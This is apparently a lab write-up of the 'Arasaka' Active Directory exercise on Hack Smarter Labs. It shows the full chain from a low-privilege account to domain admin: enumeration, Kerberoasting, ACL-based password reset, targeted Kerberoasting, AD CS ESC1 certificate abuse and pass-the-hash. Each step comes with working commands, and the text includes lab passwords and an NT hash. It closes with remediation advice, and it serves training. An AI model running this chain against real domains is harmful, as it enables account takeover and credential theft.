# Arasaka
## Overview

| Attribute        | Details           |
| ---------------- | ----------------- |
| Platform         | Hack Smarter Labs |
| Category         | Active Directory  |
| Scenario         | Assumed Breach    |
| Difficulty         | EASY    |


### Description

Arasaka is an Active Directory penetration testing lab
based on an assumed breach scenario. The assessment
begins with access to a low-privileged domain account.

The objective is to identify security misconfigurations,
analyze potential attack paths, and escalate privileges
to achieve full domain compromise.

### Skills Covered

- Active Directory Enumeration
- Kerberos Authentication
- Kerberoasting
- Access Control List (ACL) Abuse
- Password Cracking
- Active Directory Certificate Services (AD CS)
- Privilege Escalation

## Reconnaissance

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ nmap -sC -sV -T4 <DC-IP> -oN scanTCP.txt
```
### Results

| Port | Service |
|------|---------|
| 88   | Kerberos |
| 389  | LDAP |
| 445  | SMB |

The presence of Kerberos and LDAP indicates
that the target is likely a domain controller.

### Service Discovery

The Nmap scan revealed several open ports associated
with a Windows Active Directory environment.

| Port | Protocol | Service |
|------|----------|---------|
| 53   | TCP | DNS |
| 88   | TCP | Kerberos |
| 135  | TCP | MSRPC |
| 139  | TCP | NetBIOS |
| 389  | TCP | LDAP |
| 445  | TCP | SMB |
| 464  | TCP | Kerberos Password Change |
| 593  | TCP | RPC over HTTP |
| 636  | TCP | LDAPS |
| 3268 | TCP | Global Catalog |
| 3269 | TCP | Global Catalog over TLS |
| 3389 | TCP | RDP |
| 5985 | TCP | WinRM |

### Target Information

| Attribute | Value |
|-----------|-------|
| Hostname | DC01 |
| Domain | hacksmarter.local |
| FQDN | DC01.hacksmarter.local |
| NetBIOS Domain | HACKSMARTER |
| OS | Windows Server 2022 (Build 20348) |
| SMB Signing | Enabled and required |

## Initial Access

faraday:hacksmarter123

I exported zip for bloodhound to analyze AD by ldap

```bash
 ┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ nxc ldap <DC-IP> -u 'faraday' -p 'hacksmarter123' --bloodhound -c All --dns-server <DC-IP>
```


## Enumeration
Using the provided domain credentials, I performed
authenticated SMB enumeration with NetExec to identify
accessible network shares.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ nxc smb <DC-IP> -u 'faraday' -p 'hacksmarter123' --shares 
```
#### Results

 Share | Permissions | Description |
|-------|-------------|-------------|
| ADMIN$ | None reported | Remote administration |
| C$ | None reported | Default administrative share |
| IPC$ | READ | Inter-process communication |
| NETLOGON | READ | Domain logon scripts |
| SYSVOL | READ | Group Policy and domain files |

---
- Authentication was successful using the provided
  domain credentials.
- The account has read access to IPC$, NETLOGON
  and SYSVOL.
- No access permissions were reported for ADMIN$
  or C$.
- No write permissions were reported for any
  enumerated share.
---

## Credential Access

Since I had valid domain credentials and identified
Kerberos services during the initial enumeration,
I decided to check whether any service accounts
were susceptible to Kerberoasting. It was.


```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ nxc ldap <DC-IP> -u 'faraday' -p 'hacksmarter123' --kerberoasting kerberoast.txt
```
```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ hashcat kerberoast.txt /usr/share/wordlists/rockyou.txt
```
The extracted Kerberos service ticket was successfully
cracked offline, revealing the plaintext password
of the `alt.svc` domain account.

| Username | Password |
|----------|----------|
| alt.svc  | [REDACTED] |

This resulted in the compromise of an additional
Active Directory account.


## Lateral Movement
GenericAll is the most permissive ACE in Active Directory
![genericall](images/genericall.png)

so I could change the password for Yorinobu user.


```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ bloodyad -d hacksmarter.local -u 'alt.svc' -p 'babygirl1' -H <DC-IP> set password Yorinobu '[REDACTED]'
[+] Password changed successfully!
```

Authentication was successful, confirming that the
credentials for the `Yorinobu` domain account are valid.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ nxc smb <DC-IP> -u Yorinobu -p '[REDACTED]'           
SMB         <DC-IP>     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         <DC-IP>     445    DC01             [+] hacksmarter.local\Yorinobu:[REDACTED]
```


Membership in the Remote Desktop Users group
allowed me to establish an RDP session on the
target system.I also connected via RDP using Remmina to explore the desktop and user profile, but found nothing useful.

![memberofrdp](images/image-1.png)

After gaining a WinRM shell as Yorinobu, I checked the user's privileges using whoami /priv and explored the filesystem. I also connected via RDP but found nothing useful. I returned to BloodHound and checked Yorinobu's Outbound Object Control, which revealed the next attack path.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka]
└─$ evil-winrm -i <DC-IP> -u 'Yorinobu' -p '[REDACTED]'

Info: Connection successful
*Evil-WinRM* PS C:\Users\Yorinobu\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

```

## Targeted Kerberoasting - Compromising Soulkiller.svc
GenericWrite allows us to modify user attributes, including the servicePrincipalName (SPN) attribute.

I then returned to BloodHound and examined Yorinobu's Outbound Object Control, which revealed the next step in the attack path.

![genericwrite](images/genericwrite.png)

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ python3 targetedKerberoast.py -v -d 'hacksmarter.local' -u 'Yorinobu' -p '[REDACTED]' --request-user Soulkiller.svc -o soul-hash.txt
[*] Starting kerberoast attacks
[*] Attacking user (Soulkiller.svc)
[VERBOSE] SPN added successfully for (Soulkiller.svc)
[+] Writing hash to file for (Soulkiller.svc)
[VERBOSE] SPN removed successfully for (Soulkiller.svc)
```
Hashcat quickly cracked the hash of the soulkiller.svc account. I then used NetExec to validate the recovered credentials via SMB. Successful authentication confirmed that the credentials were valid.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ nxc smb <DC-IP> -u soulkiller.svc -p '[REDACTED]'
SMB         <DC-IP>     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         <DC-IP>     445    DC01             [+] hacksmarter.local\soulkiller.svc:[REDACTED] 
```


BloodHound shows that soulkiller.svc has Enroll permissions on the AI_TAKEOVER certificate template. The PublishedTo relationship confirms that the template is published on hacksmarter-DC01-CA and is available for certificate enrollment.
![enroll](images/image-2.png)



## Privilege Escalation
I used Certipy to identify vulnerable certificate templates using the soulkiller.svc account.

The enumeration confirmed that the AI_Takeover template is vulnerable to ESC1 due to the following misconfigurations:
- Client Authentication is enabled.
- Enrollee Supplies Subject is enabled.
- Manager approval is not required.
- No authorized signatures are required.
- soulkiller.svc has enrollment permissions.
These settings introduce a risk of certificate-based identity impersonation within the domain.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ certipy find -u 'Soulkiller.svc@hacksmarter.local' -p '[REDACTED]' -dc-ip <DC-IP> -text -enabled -hide-admins -vulnerable -stdout
```

[!] Vulnerabilities
 ESC1                              : Enrollee supplies subject and template allows client authentication.


I used the All Admins Cypher query in BloodHound to identify administrative accounts within the domain.
![alt text](images/image-3.png)

```bash
certipy account -u 'Soulkiller.svc' -p '[REDACTED]' -dc-ip <DC-IP> -user 'the_emperor' read
```
#### Result
```bash
[*] Reading attributes for 'the_emperor':
    cn                                  : Saburo Arasaka
    distinguishedName                   : CN=Saburo Arasaka,CN=Users,DC=hacksmarter,DC=local
    name                                : Saburo Arasaka
    objectSid                           : S-1-5-21-3154413470-3340737026-2748725799-1601
    sAMAccountName                      : the_emperor
    userPrincipalName                   : the_emperor@hacksmarter.local
```
Certipy saves the certificate and private key to the_emperor.pfx.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ certipy req -u Soulkiller.svc@hacksmarter.local -p '[REDACTED]' \
  -dc-ip <DC-IP> \
  -ca hacksmarter-DC01-CA \
  -template AI_Takeover \
  -upn the_emperor@hacksmarter.local \
  -sid 'S-1-5-21-3154413470-3340737026-2748725799-1601'

  [*] Wrote certificate and private key to 'the_emperor.pfx'
```
## PKINIT Authentication and NT Hash Extraction
```bash                           
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ certipy auth -pfx the_emperor.pfx -dc-ip <DC-IP> 
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'the_emperor@hacksmarter.local'
[*]     SAN URL SID: 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*]     Security Extension SID: 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'the_emperor.ccache'
[*] Wrote credential cache to 'the_emperor.ccache'
[*] Trying to retrieve NT hash for 'the_emperor'
[*] Got hash for 'the_emperor@hacksmarter.local': [REDACTED]
```

Checked authentetication of the_emperor user:
```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ nxc smb hacksmarter.local -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133'
SMB         <DC-IP>     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         <DC-IP>     445    DC01             [+] hacksmarter.local\the_emperor:d87640b0d83dc7f90f5f30bd6789b133 (Pwn3d!)
```
## Domain Compromise

```bash
┌──(kli㉿wallhid3r)-[~/hsm/arasaka/targetedKerberoast]
└─$ evil-winrm -i <DC-IP> -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\the_emperor\Documents> cd ../../Administrator
*Evil-WinRM* PS C:\Users\Administrator> cd "C:/Users/Administrator/Desktop/"
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----         6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----         9/21/2025   3:31 PM             32 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<flag>
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 

```

## Remediation

- **Kerberoasting:** Use strong service account passwords or gMSAs. (20-25 characters)
- **GenericAll:**(alt.svc → Yorinobu)  Remove excessive ACL permissions.
- **GenericWrite:** (Yorinobu → Soulkiller.svc): Restrict write access to sensitive user attributes.
- **AD CS ESC1:** (EnrolleeSuppliesSubject) Disable Enrollee Supplies Subject or require manager approval.
- **Administrator password:** Rotate privileged account passwords regularly.
## Lessons Learned

- Weak service account passwords can lead to credential compromise.
- Excessive ACL permissions can create unexpected attack paths.
- BloodHound is valuable for identifying privilege relationships.
- AD CS misconfigurations can lead to full domain compromise.
- Successful penetration testing requires understanding relationships, not just running tools.

## References

- [Hack Smarter](https://www.hacksmarter.org/)
- [BloodHound](https://bloodhound.specterops.io/)
- [NetExec](https://www.netexec.wiki/)
- [Certipy](https://github.com/ly4k/Certipy)
- [Targeted Kerberoasting](https://github.com/ShutdownRepo/targetedKerberoast)
- [Hashcat](https://hashcat.net/hashcat/)
- [MITRE ATT&CK – Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)






                                                                                                                    




